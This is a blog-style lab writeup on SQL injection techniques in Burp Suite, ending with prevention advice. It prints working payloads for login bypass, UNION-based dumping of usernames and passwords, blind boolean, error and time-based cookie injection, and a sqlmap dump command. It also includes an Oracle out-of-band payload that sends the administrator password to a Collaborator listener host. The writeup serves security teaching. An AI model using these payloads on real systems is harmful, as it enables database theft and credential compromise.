---
title: "SQL Injection: UNION, Blind, and Out-of-Band Techniques"
description: "From UNION-based extraction to blind inference and out-of-band exfiltration: a practical tour of SQL injection techniques in Burp Suite."
category: "web-application"
date: 2026-02-23
tags: ["sql-injection", "database", "burp"]
featured: false
draft: false
---

SQL injection remains one of the highest-impact web vulnerabilities because a single unsanitized parameter can expose an entire database. The interesting part is not the initial quote that breaks the query — it is how much information can be recovered when the application returns errors, changes its output, or gives no observable signal at all. This writeup follows the progression from in-band extraction through blind inference to out-of-band exfiltration, using Burp Suite as the primary workbench.

## Overview

Injection techniques are usually grouped by the feedback channel available to the attacker:

- **In-band (UNION and error-based):** results appear directly in the response.
- **Blind (boolean, conditional error, and time-based):** the attacker asks yes/no questions and infers data from behavior.
- **Out-of-band (OOB):** the database is forced to initiate a network interaction, carrying data to an attacker-controlled listener.

Before that, confirm the parameter is injectable: a quote, a comment sequence, and `1=1` versus `1=2` usually establish the context.

## How it works

### UNION-based extraction

`UNION SELECT` appends a second result set, so column count and types must match. Add `NULL` placeholders until the error disappears, then replace each with a string to find rendered columns. Once the shape is known, arbitrary `SELECT` statements can be projected.

Fingerprinting matters: Oracle needs a `FROM` clause and offers `dual`; MySQL and SQL Server accept `@@version` but use different comments (`#` versus `--`). Metadata lives in `information_schema` on most engines, and in `all_tables` / `all_tab_columns` on Oracle.

### Blind inference

When results are not reflected, extraction becomes a series of predicates. Boolean injection observes whether a marker appears; conditional-error injection requests a division by zero when a condition holds; time-based injection uses `pg_sleep()` or `SLEEP()` so delay encodes one bit. Binary search over character codes keeps request counts manageable.

### Out-of-band

Some queries show no visible, error, or timing difference. Databases that make network calls — such as Oracle's XML parser resolving an external entity — can be pointed at a listener. A DNS lookup confirms injection, and a subquery in the hostname exfiltrates data request by request.

## Walkthrough highlights

The entry point is often a filter parameter. Injecting a truthy predicate returns hidden rows:

```sql
' OR 1=1--
```

The same class of flaw in a login form can bypass authentication entirely by commenting out the password check:

```sql
administrator'--
```

For UNION attacks, start with a single `NULL` and increase the count until the error clears:

```sql
' UNION SELECT NULL,NULL--
```

Then identify rendered columns by substituting a marker string one position at a time:

```sql
' UNION SELECT 'abc',NULL--
```

With two text columns confirmed, the `users` table can be projected directly:

```sql
' UNION SELECT username,password FROM users--
```

Passwords come back in plaintext or as crackable hashes; both should be treated as `<REDACTED>` in any published output. On engines that only render one column, concatenate with a separator:

```sql
' UNION SELECT NULL,username||'~'||password FROM users--
```

Fingerprinting follows the same shape. On Oracle, query `v$version` from `dual`; on MySQL or SQL Server, select `@@version` and terminate with the engine's comment marker:

```sql
' UNION SELECT BANNER,NULL FROM v$version--
```

```sql
' UNION SELECT @@version,NULL#
```

Schema enumeration with `information_schema` reveals table and column names before the final extraction:

```sql
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_abcdef'--
```

On Oracle the equivalents are `all_tables` and `all_tab_columns`.

Blind boolean injection usually lives in a cookie rather than a URL parameter. A tracking cookie can be extended with a predicate that changes page content only when true:

```sql
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a'--
```

Conditional errors are useful when the response body never changes. On Oracle, `TO_CHAR(1/0)` raises an error only inside the true branch:

```sql
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

Time-based injection on PostgreSQL is a direct delay, which confirms the vulnerability before any data is inferred:

```sql
TrackingId=x'||pg_sleep(10)--
```

Wrapping the delay in a `CASE` turns it into a one-bit channel for the administrator's password. Automation helps here; `sqlmap` can target the same request with the cookie and parameter pinned:

```bash
sqlmap -u "https://LAB-ID.web-security-academy.net/filter?category=Gifts" \
  --cookie="TrackingId=xyz" -p "TrackingId" --level 3 --dbms=postgresql -T users --dump
```

On Oracle, out-of-band exfiltration abuses `EXTRACTVALUE` with an external entity. The subquery result is embedded in the hostname, so the DNS request to the Collaborator carries the secret:

```sql
TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.YOUR-COLLABORATOR-ID.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual--
```

Polling the Collaborator client shows the DNS interaction with the extracted value — `<REDACTED>` — as the subdomain.

## Detection and prevention

- Use parameterized queries and prepared statements everywhere; never concatenate user input into SQL.
- For dynamic identifiers such as sort columns, use an allowlist rather than quoting or escaping.
- Apply least privilege to the database account: no `FILE`, no network access, and no access to other schemas.
- Return generic errors and suppress database messages and stack traces.
- Disable XML external entities and outbound network access from the database server; monitor DNS egress.
- Treat WAF rules as virtual patching, not remediation. Log blocked patterns and fix the query.
- Test with both boolean and timing oracles during assessments; a silent response does not mean the parameter is safe.

## Key takeaways

- The response channel determines the technique: UNION when results reflect, inference when they do not, OOB when nothing is observable.
- Column counting and type discovery are mechanical steps, but database fingerprinting guides everything after them.
- Blind injection is slow per request but fully automatable, and time-based channels survive filters that strip quotes.
- The only durable fix is parameterization; escaping and blocklists are fragile layers around a structural flaw.
